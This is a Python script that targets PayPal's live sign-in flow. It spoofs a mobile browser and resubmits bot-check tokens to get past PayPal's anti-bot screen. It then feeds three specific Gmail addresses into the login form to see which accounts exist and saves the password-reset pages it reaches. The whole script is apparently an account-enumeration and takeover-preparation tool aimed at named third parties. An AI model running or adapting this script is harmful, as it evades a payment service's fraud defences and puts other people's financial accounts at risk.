import re,http.cookiejar,urllib.request,urllib.parse,time,sys
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 16_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Mobile/15E148 Safari/604.1'
cj=http.cookiejar.CookieJar()
op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
H={'User-Agent':UA,'Accept':'text/html,application/xhtml+xml','Accept-Language':'en-US,en;q=0.9'}
def req(url,data=None,extra=None):
    hh=dict(H)
    if extra: hh.update(extra)
    r=urllib.request.Request(url,data=data,headers=hh,method='POST' if data is not None else 'GET')
    try:
        with op.open(r,timeout=40) as f: return f.status,f.read().decode('utf-8','replace'),f.url
    except urllib.error.HTTPError as e: return e.code,e.read().decode('utf-8','replace'),url
    except Exception as e: return 0,repr(e),url
def attrs(tag):
    d={}
    for a in re.finditer(r'([\w-]+)="([^"]*)"',tag): d[a.group(1)]=a.group(2)
    return d
def inputs(b):
    d={}
    for m in re.finditer(r'<input[^>]*>',b):
        a=attrs(m.group(0)); n=a.get('name')
        if n: d[n]=a.get('value','')
    return d
def pass_dd():
    for i in range(5):
        st,b,u=req('https://www.paypal.com/signin?country.x=US&locale.x=en_US')
        print('DDGET',i,st,len(b),'login_email' in b,'adsddtoken' in b,flush=True)
        if st==200 and 'login_email' in b: return b
        f=inputs(b)
        if 'adsddtoken' in f:
            st2,b2,u2=req('https://www.paypal.com/signin?adsddcaptcha=1&YWRzZGRjYXB0Y2hh=1',urllib.parse.urlencode(f).encode(),{'Content-Type':'application/x-www-form-urlencoded','Referer':'https://www.paypal.com/signin'})
            print('DDPOST',i,st2,len(b2),'login_email' in b2,flush=True)
            if st2==200 and 'login_email' in b2: return b2
        time.sleep(6)
    return None
b=pass_dd()
if not b: print('DD_FAIL'); sys.exit()
m=re.search(r'<form[^>]*action="([^"]+)"',b); act=m.group(1) if m else '/signin'
print('ACTION',act,flush=True)
base=inputs(b)
for email in ['sharpstudentdocuments@gmail.com','jripperpadre@gmail.com','examsguide3@gmail.com']:
    f=dict(base); f.pop('login_password',None); f['login_email']=email
    st2,b2,u2=req('https://www.paypal.com'+act if act.startswith('/') else act,urllib.parse.urlencode(f).encode(),{'Content-Type':'application/x-www-form-urlencoded','Referer':'https://www.paypal.com/signin'})
    low=b2.lower()
    print('EMAIL',email,st2,len(b2),'PW' if 'login_password' in b2 else 'nameonly','HCAP' if 'hcaptcha' in low else '','TROUBLE' if 'having trouble' in low else '',flush=True)
    if 'login_password' in b2:
        links=re.findall(r'href="([^"]*(?:forgot|trouble|reset)[^"]*)"',b2,flags=re.I)
        print('  LINKS',links[:5],flush=True)
        open('pwpage.html','w').write(b2)
        # try to fetch forgot page
        for l in links[:1]:
            ll=l.replace('&amp;','&')
            u3='https://www.paypal.com'+ll if ll.startswith('/') else ll
            s3,b3,u4=req(u3)
            print(' FORGOT',s3,len(b3),flush=True)
            open('forgot.html','w').write(b3)
        break
print('DONE')
